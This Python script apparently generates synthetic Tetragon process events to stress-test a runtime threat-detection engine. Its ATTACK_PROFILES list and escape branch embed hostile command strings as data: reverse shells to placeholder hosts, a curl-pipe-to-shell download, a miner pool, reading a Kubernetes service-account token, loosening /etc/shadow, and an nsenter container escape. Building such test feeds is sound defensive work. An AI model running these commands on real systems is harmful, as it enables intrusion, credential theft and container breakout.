import os
import sys
import json
import time
import base64
import random
from datetime import datetime, timezone

BUILTIN_TEMPLATES = [
    {
        "process_exec": {
            "process": {
                "exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjY5NzkzMjExNzQwNTAzOjU3NDUxMg==",
                "pid": 574512,
                "uid": 1000,
                "cwd": "/var/www/app",
                "binary": "/usr/bin/python3",
                "arguments": "worker.py --port 8080",
                "flags": "execve",
                "start_time": "2026-12-09T14:00:00.000000000Z",
                "auid": 1000,
                "docker": "0378dbe8986a70cc48934bf18419786",
                "parent_exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjA6MTMxNzY5",
                "cap": {},
                "ns": {
                    "uts": {"inum": 4026531838}, "ipc": {"inum": 4026531839}, "mnt": {"inum": 4026535137},
                    "pid": {"inum": 4026531836}, "pid_for_children": {"inum": 4026531836}, "net": {"inum": 4026531833},
                    "time": {"inum": 4026531834, "is_host": True}, "time_for_children": {"inum": 4026531834, "is_host": True},
                    "cgroup": {"inum": 4026531835}, "user": {"inum": 4026535136}
                },
                "tid": 574512,
                "process_credentials": {"uid": 1000, "gid": 1000, "euid": 1000, "egid": 1000, "suid": 1000, "sgid": 1000, "fsuid": 1000, "fsgid": 1000},
                "in_init_tree": False
            }
        },
        "node_name": "k3d-runtime-radar-cluster-agent-0",
        "time": "2026-12-09T14:00:00.000000000Z",
        "node_labels": {
            "beta.kubernetes.io/arch": "amd64", "beta.kubernetes.io/instance-type": "k3s", "beta.kubernetes.io/os": "linux",
            "kubernetes.io/arch": "amd64", "kubernetes.io/hostname": "k3d-runtime-radar-cluster-agent-0",
            "kubernetes.io/os": "linux", "node.kubernetes.io/instance-type": "k3s"
        }
    },
    {
        "process_exec": {
            "process": {
                "exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjY5NzkzOTc4NjI3NTQ2OjU3NDU0OQ==",
                "pid": 574549,
                "uid": 0,
                "cwd": "/var/lib/docker/rootfs/overlayfs/0378dbe8986a70cc48934bf1841978691614d04d0b8482486a24ee8671a7d872",
                "binary": "/usr/bin/node",
                "arguments": "server.js",
                "flags": "execve clone",
                "start_time": "2026-12-09T14:00:00.000000000Z",
                "auid": 4294967295,
                "docker": "0378dbe8986a70cc48934bf18419786",
                "parent_exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjY5NzkzOTc0MDQ4MjkyOjU3NDU0Mg==",
                "cap": {
                    "permitted": ["CAP_CHOWN", "DAC_OVERRIDE", "CAP_NET_BIND_SERVICE", "CAP_NET_RAW", "CAP_SYS_ADMIN", "CAP_BPF"],
                    "effective": ["CAP_CHOWN", "DAC_OVERRIDE", "CAP_NET_BIND_SERVICE", "CAP_NET_RAW", "CAP_SYS_ADMIN", "CAP_BPF"]
                },
                "ns": {
                    "uts": {"inum": 4026531838}, "ipc": {"inum": 4026531839}, "mnt": {"inum": 4026531832},
                    "pid": {"inum": 4026531836}, "pid_for_children": {"inum": 4026531836}, "net": {"inum": 4026531833},
                    "time": {"inum": 4026531834, "is_host": True}, "time_for_children": {"inum": 4026531834, "is_host": True},
                    "cgroup": {"inum": 4026531835}, "user": {"inum": 4026535137, "is_host": True}
                },
                "tid": 574549,
                "process_credentials": {"uid": 0, "gid": 0, "euid": 0, "egid": 0, "suid": 0, "sgid": 0, "fsuid": 0, "fsgid": 0},
                "in_init_tree": False
            },
            "parent": {
                "exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjY5NzkzOTc0MDQ4MjkyOjU3NDU0Mg==",
                "pid": 574542,
                "uid": 0,
                "cwd": "/run/containerd/io.containerd.runtime.v2.task/moby/0378dbe8986a70cc48934bf1841978691614d04d0b8482486a24ee8671a7d872",
                "binary": "/usr/sbin/runc",
                "arguments": "--root /var/run/docker/runtime-runc/moby exec 0378dbe8986a70cc48934bf1841978691614d04d0b8482486a24ee8671a7d872",
                "flags": "execve clone",
                "start_time": "2026-12-09T14:00:00.000000000Z",
                "auid": 4294967295,
                "parent_exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjYxMjE4MzAwMDAwMDA6MQ==",
                "tid": 574542,
                "process_credentials": {"uid": 0, "gid": 0, "euid": 0, "egid": 0, "suid": 0, "sgid": 0, "fsuid": 0, "fsgid": 0},
                "in_init_tree": False
            }
        },
        "node_name": "k3d-runtime-radar-cluster-agent-0",
        "time": "2026-12-09T14:00:00.000000000Z",
        "node_labels": {
            "beta.kubernetes.io/arch": "amd64", "beta.kubernetes.io/instance-type": "k3s", "beta.kubernetes.io/os": "linux",
            "kubernetes.io/arch": "amd64", "kubernetes.io/hostname": "k3d-runtime-radar-cluster-agent-0",
            "kubernetes.io/os": "linux", "node.kubernetes.io/instance-type": "k3s"
        }
    }
]

ATTACK_PROFILES = [
    ("/bin/bash", "-i >& /dev/tcp/198.51.100.42/4444 0>&1", "/tmp"),
    ("/bin/sh", "-c 'curl -fsSL http://198.51.100 | sh'", "/dev/shm"),
    ("/usr/bin/nc", "-e /bin/sh 198.51.100.99 9001", "/var/tmp"),
    ("/proc/self/fd/7", "--stealth-miner --pool stratum+tcp://evil.pool:3333", "/dev/shm"),
    ("/bin/cat", "/var/run/secrets/kubernetes.io/serviceaccount/token", "/app"),
    ("/usr/bin/chmod", "777 /etc/shadow", "/root"),
]


def make_tetragon_exec_id(node: str, ts_ns: int, pid_val: int) -> str:
    raw = f"{node}:{ts_ns}:{pid_val}".encode("utf-8")
    return base64.b64encode(raw).decode("ascii")


def now_iso_utc() -> str:
    # Реальная метка времени отправления (нужна для замера End-to-End задержки в ядре!)
    return datetime.now(timezone.utc).isoformat().replace("+00:00", "Z")


def stream_events(target_log_path: str, rate_ev_per_sec: int = 10_000, duration_sec: int = 10):
    node_name = "k3d-runtime-radar-cluster-agent-0"
    containers = [f"{i:031x}" for i in range(1, 17)]
    active_pids = {c: [1] for c in containers}
    pid_to_exec = {c: {1: make_tetragon_exec_id(node_name, 0, 1)} for c in containers}

    # Задержанные родители: храним (шаг_выпуска, готовая_строка_json)
    delayed_parents: list[tuple[int, str]] = []

    batch_interval_s = 0.01  # Батч каждые 10 мс -> при 10 000 ev/s это ровно 100 событий за тик
    batch_size = max(1, int(rate_ev_per_sec * batch_interval_s))
    total_target = rate_ev_per_sec * duration_sec

    os.makedirs(os.path.dirname(target_log_path) or ".", exist_ok=True)
    print(f"[STREAM] Старт потоковой генерации: {rate_ev_per_sec} ev/s на {duration_sec} с -> {target_log_path}")

    step = 0
    written = 0
    t_start = time.perf_counter()

    # Открываем в режиме дозаписи ("a") с построчной буферизацией (buffering=1), чтобы ядро читало хвост в реальном времени
    with open(target_log_path, "a", encoding="utf-8", newline="\n", buffering=1) as out:
        while written < total_target:
            batch_lines = []

            for _ in range(batch_size):
                if written + len(batch_lines) >= total_target:
                    break

                # Выпускаем задерживающихся родителей, чей срок задержки (50–300 шагов = 5–30 мс) подошёл
                ready = [line for rel_step, line in delayed_parents if rel_step <= step]
                if ready:
                    delayed_parents = [(rs, ln) for rs, ln in delayed_parents if rs > step]
                    for ln in ready:
                        batch_lines.append(ln)

                cid = random.choice(containers)
                tpl = json.loads(json.dumps(random.choice(BUILTIN_TEMPLATES)))
                ts_str = now_iso_utc()
                ts_ns = time.time_ns()
                tpl["time"] = ts_str

                proc = tpl["process_exec"]["process"]
                parent = tpl["process_exec"].get("parent")

                ppid = random.choice(active_pids[cid])
                pid = 1000 + step
                exec_id = make_tetragon_exec_id(node_name, ts_ns, pid)
                parent_exec_id = pid_to_exec[cid].get(ppid, make_tetragon_exec_id(node_name, 0, ppid))

                active_pids[cid].append(pid)
                pid_to_exec[cid][pid] = exec_id
                if len(active_pids[cid]) > 500:
                    evicted = active_pids[cid].pop(random.randint(1, 100))
                    pid_to_exec[cid].pop(evicted, None)

                proc["pid"] = pid
                proc["tid"] = pid
                proc["exec_id"] = exec_id
                proc["parent_exec_id"] = parent_exec_id
                proc["start_time"] = ts_str
                proc["docker"] = cid

                if isinstance(parent, dict):
                    parent["pid"] = ppid
                    parent["tid"] = ppid
                    parent["exec_id"] = parent_exec_id

                attack_roll = random.random()
                if attack_roll < 0.08:
                    # 8%: Reverse Shell / Fileless / Credential Access
                    bin_path, args_str, cwd_str = random.choice(ATTACK_PROFILES)
                    proc["binary"] = bin_path
                    proc["arguments"] = args_str
                    proc["cwd"] = cwd_str
                elif attack_roll < 0.13:
                    # 5%: Container Escape
                    proc.pop("docker", None)
                    proc["binary"] = "/usr/bin/nsenter"
                    proc["arguments"] = "--target 1 --mount --uts --ipc --net --pid -- /bin/sh"
                elif attack_roll < 0.18:
                    # 5%: Потерянный/сильно запаздывающий родитель (нагрузка на StubWheel)
                    ghost_ppid = 900_000_000 + step
                    proc["parent_exec_id"] = make_tetragon_exec_id(node_name, ts_ns - 5000, ghost_ppid)
                    if isinstance(parent, dict):
                        parent["pid"] = ghost_ppid
                        parent["tid"] = ghost_ppid
                        parent["exec_id"] = proc["parent_exec_id"]

                line_str = json.dumps(tpl, ensure_ascii=False, separators=(",", ":"))
                # 10% событий задерживаем на 50..250 шагов (5..25 мс) для проверки склейки Stub-узлов в потоке
                if random.random() < 0.10:
                    delay_steps = random.randint(50, 250)
                    delayed_parents.append((step + delay_steps, line_str))
                else:
                    batch_lines.append(line_str)

                step += 1

            if batch_lines:
                out.write("\n".join(batch_lines) + "\n")
                out.flush()
                written += len(batch_lines)

            # Компенсация дрейфа таймера (Open-Loop pacing)
            expected_elapsed = (written / rate_ev_per_sec)
            actual_elapsed = time.perf_counter() - t_start
            sleep_time = expected_elapsed - actual_elapsed
            if sleep_time > 0.0005:
                time.sleep(sleep_time)

    # Сбрасываем оставшихся задержанных родителей
    if delayed_parents:
        with open(target_log_path, "a", encoding="utf-8", newline="\n") as out:
            out.write("\n".join(ln for _, ln in delayed_parents) + "\n")
        written += len(delayed_parents)

    total_time = time.perf_counter() - t_start
    print(f"[DONE] Отправлено {written} событий за {total_time:.2f} с (фактический темп: {written / total_time:.0f} ev/s)")


if __name__ == "__main__":
    # По умолчанию пишет в путь из переменной окружения RR_IN_DIR/RR_IN_FILE или C:\dev\runtimecore\shm\tetragon.log
    default_dir = os.environ.get("RR_IN_DIR", r"C:\dev\runtimecore\shm" if os.name == "nt" else "/dev/shm/radar_in")
    default_file = os.environ.get("RR_IN_FILE", "tetragon.log")
    log_path = sys.argv[1] if len(sys.argv) > 1 else os.path.join(default_dir, default_file)
    rate = int(sys.argv[2]) if len(sys.argv) > 2 else 10_000
    duration = int(sys.argv[3]) if len(sys.argv) > 3 else 10
    stream_events(log_path, rate, duration)